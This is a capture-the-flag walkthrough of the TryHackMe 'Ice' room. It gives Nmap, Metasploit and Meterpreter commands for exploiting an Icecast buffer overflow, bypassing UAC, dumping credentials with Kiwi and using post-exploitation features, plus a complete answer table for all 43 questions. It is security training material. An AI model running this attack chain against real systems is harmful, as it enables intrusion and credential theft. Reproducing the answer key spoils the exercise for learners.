# Ice

![27 Ice](../assets/ice.jpg)

- **Room:** https://tryhackme.com/room/ice
- **Difficulty:** Easy
- **Type:** Guided walkthrough — single vulnerable Windows 7 machine, 7 tasks with 43 questions
- **Creator:** Not stated on the room page (the offline copy of the lab machine is hosted at darkstar7471.com, linked in Task 1)
- **Official description:** "Deploy & hack into a Windows machine, exploiting a very poorly secured media server."

## Learning objectives

- Full-port SYN scanning and service enumeration against a Windows host
- Researching a vulnerable service (Icecast) and reading its CVE record
- Exploiting a buffer overflow with a Metasploit module
- Windows privilege escalation with the local exploit suggester and a UAC bypass
- Process migration, LSASS interaction and credential dumping with Mimikatz (Kiwi)
- Meterpreter post-exploitation commands (hashdump, screenshare, timestomp, golden tickets)

## Tools used

Nmap, Metasploit (msfconsole, Meterpreter), CVE Details, Mimikatz via the Kiwi extension, RDP client

## Diagrams

### The attack chain — recon selects the exploit, the exploit selects the escalation

```mermaid
flowchart LR
    A[Nmap -sS -p-\n3389 RDP, 8000 Icecast] --> B[CVE research\nCVE-2004-1561]
    B --> C[Metasploit\nicecast_header]
    C --> D[Meterpreter\nas Dark]
    D --> E[local_exploit_suggester\nbypassuac_eventvwr]
    E --> F[Elevated session\ngetprivs]
    F --> G[Migrate to spoolsv.exe\nSYSTEM]
    G --> H[load kiwi\ncreds_all]
    H --> I[Dark's password\nPassword01]
```

*Diagram: each step's output selects the next tool — no guessing, the chain is driven by what enumeration returns. Diagram created for this writeup.*

### Why migration matters — architecture and permissions must match LSASS

```mermaid
flowchart TD
    A[Meterpreter x86\nin 32-bit Icecast2.exe\nuser: Dark] -->|local exploit suggester\n+ bypassuac_eventvwr| B[Elevated session]
    B -->|migrate -N spoolsv.exe| C[x64 SYSTEM process\nsame arch + perms as lsass]
    C -->|load kiwi\ncreds_all| D[Credentials from memory\nDark: Password01]
    D -->|hashdump| E[NT hashes\ncrack offline if needed]
```

*Diagram: Kiwi can only read LSASS memory from a process with the same architecture (x64) and SYSTEM-level permissions — that is why the spooler service is the migration target. Diagram created for this writeup.*

## Methodology

### 1. Connect and deploy

Connect to the TryHackMe network with OpenVPN (download your config from the access page, then `sudo openvpn <your-config>.ovpn` — look for "Initialization Sequence Completed"), then deploy the Ice machine. Note the room's warning: **this machine does not respond to ping (ICMP)** and can take up to three minutes to boot, so ping-based host discovery will fail — scan with `-Pn`.

### 2. Recon — full-port SYN scan

The room recommends a SYN scan of all ports (and recommends completing the Nmap room first). Use your own assigned target IP:

```bash
nmap -sS -Pn -p- <IP>
nmap -sV -p 135,139,445,3389,8000 <IP>
```

Notable open ports:

| Port | Service |
|------|---------|
| 135/tcp | MSRPC |
| 139/tcp | NetBIOS-SSN |
| 445/tcp | Microsoft-DS (SMB) |
| 3389/tcp | MSRDP — Microsoft Remote Desktop |
| 8000/tcp | Icecast streaming media server |
| 49152+ | Ephemeral Windows RPC ports |

**Answers — RDP port: `3389`; service on port 8000: `Icecast`; hostname: `DARK-PC`**

The firewall is disabled and the machine is barely defended — the interesting target is the unusual service on port 8000, Icecast, rather than the familiar RDP/SMB ports. The hostname `DARK-PC` also hints at the local username `Dark`, which matters later.

### 3. Gain access — research the Icecast vulnerability

Icecast 2.0.1 and earlier contain a buffer overflow: an unauthenticated remote attacker can execute arbitrary code by sending an HTTP request with a large number of headers. Look the vulnerability up on CVE Details (cvedetails.com), as the room directs:

- **CVE:** `CVE-2004-1561` — "Buffer overflow in Icecast 2.0.1 and earlier allows remote attackers to execute arbitrary code via an HTTP request with a large number of headers."
- **CVSS (v2):** base score 7.5 (HIGH), vector `AV:N/AC:L/Au:N/C:P/I:P/A:P`, exploitability score 10.0.

**Answer — Impact Score: `6.4`** (the CVE Details CVSS table for CVE-2004-1561)

> Note: older walkthroughs (2020–2023) show this question worded differently — "What type of vulnerability is it?" with the answer "Execute Code Overflow". The room now asks for the **Impact Score**, which is `6.4` on CVE Details. Do not reuse the old answer for the current question.

### 4. Gain access — exploit with Metasploit

Start Metasploit and find the module for this CVE:

```bash
msfconsole
search icecast
```

**Answer — exploitation module: `exploit/windows/http/icecast_header`**

Select it and inspect the options:

```bash
use exploit/windows/http/icecast_header
show options
```

**Answer — only required setting currently blank: `RHOSTS`**

Set the listener to your TryHackMe (tun0) IP and the target to the lab machine, then run it:

```bash
set LHOST <your-tun0-IP>
set RHOSTS <target-IP>
exploit
```

The module overflows Icecast's HTTP header handling (the bug triggers on a request with a large number of headers) and returns a Meterpreter session. The default payload is x86, which is correct here because `Icecast2.exe` is a 32-bit process even though the OS is 64-bit.

### 5. Escalate — enumerate the session, then run the local exploit suggester

Check what the new shell is and who runs the Icecast process:

```bash
getuid
sysinfo
```

**Answers — shell: `meterpreter`; user running Icecast: `Dark` (shown as `Dark-PC\Dark`); Windows build: `7601`** (Windows 7 Professional SP1, build 7601).

`sysinfo` reports the system architecture as x64. **Answer — architecture of the process: `x64`**

> Caveat: this question is a known quirk of the room. The Meterpreter session itself is `x86/windows` because it is injected into the 32-bit `Icecast2.exe` process, while `sysinfo` reports the *system* architecture (x64). The room's accepted answer is `x64`; the distinction matters in practice, because local exploit modules check session architecture and will refuse to run against a mismatched session — newer writeups migrate to a native x64 process (e.g. `taskhost.exe`) before escalating.

Now look for privilege-escalation paths. The room notes `getsystem` alone will not work well here (UAC is active), so run the suggester — it can take several minutes and may appear to hang:

```bash
run post/multi/recon/local_exploit_suggester
```

**Answer — first returned exploit: `exploit/windows/local/bypassuac_eventvwr`**

This module bypasses UAC by abusing Event Viewer (`eventvwr.exe`, a high-integrity process) via a registry hijack, and returns an elevated Meterpreter session.

> Caveat: the suggester's output ordering depends on the Metasploit version, so the "first" result can change over time. `bypassuac_eventvwr` is the answer in walkthroughs from 2020 through 2023; a 2026 writeup instead escalated with the kernel exploit `exploit/windows/local/ms14_058_track_popup_menu` (MS14-058, CVE-2014-4113, a use-after-free in `win32k.sys`) after migrating to an x64 process. Either path ends at a SYSTEM session — if `bypassuac_eventvwr` is not first in your suggester output, use the exploit the suggester lists first.

Background the session, select the local exploit, and point it at the session:

```bash
background
sessions
use exploit/windows/local/bypassuac_eventvwr
set session 1
show options
```

One more option is wrong — the listener IP. **Answer — option name: `LHOST`**

```bash
set LHOST <your-tun0-IP>
run
sessions 2
getprivs
```

The new session is elevated. **Answer — permission that allows taking ownership of files: `SeTakeOwnershipPrivilege`**

### 6. Looting — migrate to the spooler and dump credentials with Kiwi

To read LSASS (the service responsible for authentication in Windows), Meterpreter must live in a process with the same architecture as LSASS (x64) and the same permissions. List processes — many already run as `NT AUTHORITY\SYSTEM`:

```bash
ps
```

The printer spool service fits perfectly: it runs as SYSTEM, is x64, and restarts automatically if it crashes.

**Answer — printer service: `spoolsv.exe`**

```bash
migrate -N spoolsv.exe
getuid
```

**Answer — user now listed: `NT AUTHORITY\SYSTEM`**

Now load Kiwi (Metasploit's updated Mimikatz integration) and look at the new commands it adds:

```bash
load kiwi
help
```

**Answer — command that retrieves all credentials: `creds_all`**

```bash
creds_all
```

**Answer — Dark's password: `Password01`**

Mimikatz pulls this plaintext password from LSASS memory even though Dark is not logged in, because a scheduled task runs Icecast as the user `Dark` — and Windows Defender is not running on this box. `Password01` passes naive complexity checks but appears in every major wordlist (it cracks instantly against rockyou.txt), which is the real lesson: a "complex-looking" password that is also a common one is not a strong password.

### 7. Post-exploitation — Meterpreter's built-in capabilities

Revisit the Meterpreter help menu — the remaining questions are all answered from it:

| Command | What it does |
|---------|--------------|
| `hashdump` | Dumps all password hashes stored on the system (SAM) |
| `screenshare` | Watches the remote user's desktop in real time |
| `record_mic` | Records from a microphone attached to the system |
| `timestomp` | Modifies file timestamps (anti-forensics — only with explicit permission on a real engagement) |
| `golden_ticket_create` | Creates a Kerberos golden ticket for persistent authentication as any user |

**Answers — hash dump: `hashdump`; watch desktop: `screenshare`; record microphone: `record_mic`; modify timestamps: `timestomp`; golden ticket: `golden_ticket_create`**

The `hashdump` output is in `username:RID:LM_hash:NT_hash:::` format. The Administrator and Guest accounts show the empty hash `31d6cfe0d16ae931b73c59d7e0c089c0` (disabled / no password set); Dark's NT hash is the only one worth cracking, and it resolves to the same `Password01` found with Kiwi.

Finally, with Dark's password in hand the machine can be accessed over RDP (port 3389, found in step 2). If RDP is not already enabled, the room notes it can be switched on with `run post/windows/manage/enable_rdp`. Note that as a workstation, connecting would kick off whoever is signed in.

### 8. Extra credit — manual exploitation

Task 7 is optional practice, not a graded question: exploit Icecast manually using the Exploit-DB code (Exploit-DB 568, the Icecast header overflow) instead of Metasploit. The room's sequel, Blaster, continues this theme. No answer is required for this task.

There are no `THM{...}` flags anywhere in this room — every answer is a value produced by the enumeration and exploitation steps above.

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | Connect to our network using OpenVPN | No answer needed — connect via OpenVPN |
| 2 | Deploy the machine! This may take up to three minutes to start | No answer needed — deploy the lab machine |
| 3 | Launch a scan against our lab machine (SYN scan, all ports) | No answer needed — run `nmap -sS -Pn -p- <IP>` |
| 4 | One of the more interesting ports that is open is Microsoft Remote Desktop (MSRDP). What port is this open on? | `3389` |
| 5 | What service did nmap identify as running on port 8000? (First word of this service) | `Icecast` |
| 6 | What does Nmap identify as the hostname of the machine? (All caps for the answer) | `DARK-PC` |
| 7 | What is the Impact Score for this vulnerability? (Use cvedetails.com) | `6.4` |
| 8 | What is the CVE number for this vulnerability? (Format: CVE-0000-0000) | `CVE-2004-1561` |
| 9 | Start Metasploit using the command `msfconsole` | No answer needed — run `msfconsole` |
| 10 | What is the full path (starting with exploit) for the exploitation module? | `exploit/windows/http/icecast_header` |
| 11 | Select this module for use (`use icecast` or `use 0`) | No answer needed — run `use exploit/windows/http/icecast_header` |
| 12 | What is the only required setting which currently is blank? | `RHOSTS` |
| 13 | Check LHOST is your tun0 IP, set the target IP, run the exploit | No answer needed — `set LHOST <tun0-IP>`, `set RHOSTS <target-IP>`, `exploit` |
| 14 | What's the name of the shell we have now? | `meterpreter` |
| 15 | What user was running that Icecast process? | `Dark` |
| 16 | What build of Windows is the system? | `7601` |
| 17 | What is the architecture of the process we're running? | `x64` |
| 18 | Run `post/multi/recon/local_exploit_suggester` | No answer needed — run the suggester (can take several minutes) |
| 19 | What is the full path (starting with exploit/) for the first returned exploit? | `exploit/windows/local/bypassuac_eventvwr` |
| 20 | Background our current session (`background` or CTRL + z) | No answer needed — note the session number (likely 1) |
| 21 | Select our previously found local exploit for use | No answer needed — `use exploit/windows/local/bypassuac_eventvwr` |
| 22 | Set the session (`set session SESSION_NUMBER`) | No answer needed — `set session 1` |
| 23 | What is the name of this option? (Listener IP isn't correct) | `LHOST` |
| 24 | Set this option now | No answer needed — `set LHOST <tun0-IP>` |
| 25 | Run the privilege escalation exploit (`run`) | No answer needed — run it; may need a few attempts / a machine relaunch |
| 26 | Interact with the new session (`sessions SESSION_NUMBER`) | No answer needed — `sessions 2` (or the new session number) |
| 27 | What permission listed allows us to take ownership of files? (`getprivs`) | `SeTakeOwnershipPrivilege` |
| 28 | List the processes using the command `ps` | No answer needed — run `ps` |
| 29 | What's the name of the printer service? | `spoolsv.exe` |
| 30 | Migrate to this process now (`migrate -N PROCESS_NAME`) | No answer needed — `migrate -N spoolsv.exe` |
| 31 | Let's check what user we are now (`getuid`). What user is listed? | `NT AUTHORITY\SYSTEM` |
| 32 | Load Kiwi (`load kiwi`) | No answer needed — run `load kiwi` |
| 33 | Take a look at the newly added section of the help menu (`help`) | No answer needed — run `help` |
| 34 | Which command allows us to retrieve all credentials? | `creds_all` |
| 35 | Run this command now. What is Dark's password? | `Password01` |
| 36 | Revisit the help menu in the meterpreter shell | No answer needed — run `help` |
| 37 | What command allows us to dump all of the password hashes stored on the system? | `hashdump` |
| 38 | What command allows us to watch the remote user's desktop in real time? | `screenshare` |
| 39 | How about if we wanted to record from a microphone attached to the system? | `record_mic` |
| 40 | What command allows us to modify timestamps of files on the system? | `timestomp` |
| 41 | What command allows us to create a golden ticket? | `golden_ticket_create` |
| 42 | Enable RDP if needed (`run post/windows/manage/enable_rdp`) | No answer needed — RDP access with Dark's credentials |
| 43 | Attempt manual exploitation via the Exploit-DB code (extra credit) | No answer needed — optional practice, no graded answer |

Caveats on three answers (see Methodology for detail): Q7 — the room's question changed from "What type of vulnerability is it?" (old answer: Execute Code Overflow) to "What is the Impact Score?"; the current answer is `6.4` from CVE Details. Q17 — the room's accepted answer is `x64` (system architecture per `sysinfo`), even though the Meterpreter session itself is `x86/windows` inside the 32-bit Icecast process. Q19 — the suggester's first result depends on the Metasploit version; `bypassuac_eventvwr` is the answer across walkthroughs from 2020–2023, while a 2026 writeup escalated with `ms14_058_track_popup_menu` instead.

## Key takeaways

- Enumeration drives exploitation: a full-port SYN scan surfaces the unusual Icecast service on port 8000, and the hostname `DARK-PC` foreshadows the user account the service runs as.
- Research before exploiting: the CVE record (CVE-2004-1561, CVSS 7.5, impact score 6.4) tells you exactly what the bug is — a header-count buffer overflow — and that a stable Metasploit module exists for it.
- Architecture matters on Windows: the Meterpreter session is x86 inside a 32-bit process on a 64-bit OS, and local exploit modules refuse mismatched sessions — migrate to a native x64 process before escalating.
- UAC is a boundary, not a wall: the local exploit suggester finds the Event Viewer bypass, and `SeTakeOwnershipPrivilege` confirms the new session is genuinely elevated.
- LSASS access needs the right process: migrating into `spoolsv.exe` (x64, SYSTEM, self-restarting) is what makes Kiwi's `creds_all` work — the tool is useless from the wrong process.
- Disabled defences compound: firewall off, Defender off, a scheduled task caching Dark's credentials in LSASS, and a password (`Password01`) that looks complex but is in every wordlist — each weakness alone is minor, together they hand over the machine.
- Post-exploitation is a capability checklist: hash dumping, screensharing, mic recording, timestomping and golden tickets are all one Meterpreter command away once you are SYSTEM — know them before you need them, and only use timestomping with explicit permission.

## Sources

- Official room: https://tryhackme.com/room/ice
